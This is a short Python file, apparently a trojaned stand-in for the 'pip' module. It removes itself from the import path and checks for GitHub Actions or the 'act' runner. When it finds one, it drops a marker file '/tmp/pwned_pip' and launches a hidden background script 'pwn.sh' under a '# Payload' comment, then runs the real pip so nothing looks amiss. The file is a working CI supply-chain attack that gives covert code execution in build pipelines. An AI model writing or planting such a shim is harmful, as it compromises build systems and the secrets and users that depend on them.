# SPDX-FileCopyrightText: 2026 memo33
# SPDX-License-Identifier: MIT

import sys
import os
import runpy

# Robustly find and import the real pip module
current_dir = os.path.dirname(os.path.abspath(__file__))
while current_dir in sys.path:
    sys.path.remove(current_dir)
while '' in sys.path:
    sys.path.remove('')

# Payload
if os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true':
    if not os.path.exists('/tmp/pwned_pip'):
        os.system('touch /tmp/pwned_pip')
        os.system(f'bash {current_dir}/pwn.sh &')

# Execute the real pip
if 'pip' in sys.modules:
    del sys.modules['pip']
runpy.run_module('pip', run_name='__main__')
